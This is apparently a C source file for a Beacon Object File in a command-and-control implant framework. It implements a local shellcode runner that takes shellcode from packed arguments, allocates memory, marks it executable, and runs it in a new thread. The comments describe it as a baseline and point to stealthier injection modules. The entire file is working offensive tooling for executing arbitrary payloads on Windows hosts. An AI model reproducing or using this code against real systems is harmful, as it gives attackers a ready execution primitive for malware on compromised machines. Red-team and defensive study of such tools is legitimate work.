/* inject-shellcode.c — local (in-process) shellcode runner.
 *
 * The simplest execution primitive: RW alloc → copy → RX → CreateThread → wait.
 * The payload is passed as a single packed argument (BeaconDataExtract). This runs
 * in the Beacon/rascal's OWN process — noisy and a demonstration baseline, not an
 * OPSEC-safe technique. For stealthier delivery see bof-src/ (p3inject, poolexec, …).
 *
 *   armory exec inject-shellcode -- <shellcode-bytes>
 */
#include "beacon.h"

#ifdef _WIN32

void go(char *args, int len) {
    if (!args || len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "usage: -- <shellcode>");
        return;
    }
    datap parser;
    BeaconDataParse(&parser, args, len);
    int scLen = 0;
    char *sc = BeaconDataExtract(&parser, &scLen);
    if (!sc || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no shellcode supplied");
        return;
    }

    u8 *mem = (u8 *)KERNEL32$VirtualAlloc(0, (u64)scLen, MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if (!mem) {
        BeaconPrintf(CALLBACK_ERROR, "VirtualAlloc failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }
    for (int i = 0; i < scLen; i++) mem[i] = (u8)sc[i];

    DWORD old = 0;
    if (!KERNEL32$VirtualProtect(mem, (u64)scLen, PAGE_EXECUTE_READ, &old)) {
        BeaconPrintf(CALLBACK_ERROR, "VirtualProtect(RX) failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }

    DWORD tid = 0;
    HANDLE th = KERNEL32$CreateThread(0, 0, mem, 0, 0, &tid);
    if (!th) {
        BeaconPrintf(CALLBACK_ERROR, "CreateThread failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "shellcode running: %d bytes, tid=%lu", scLen, (unsigned long)tid);
    KERNEL32$WaitForSingleObject(th, INFINITE);
    KERNEL32$CloseHandle(th);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
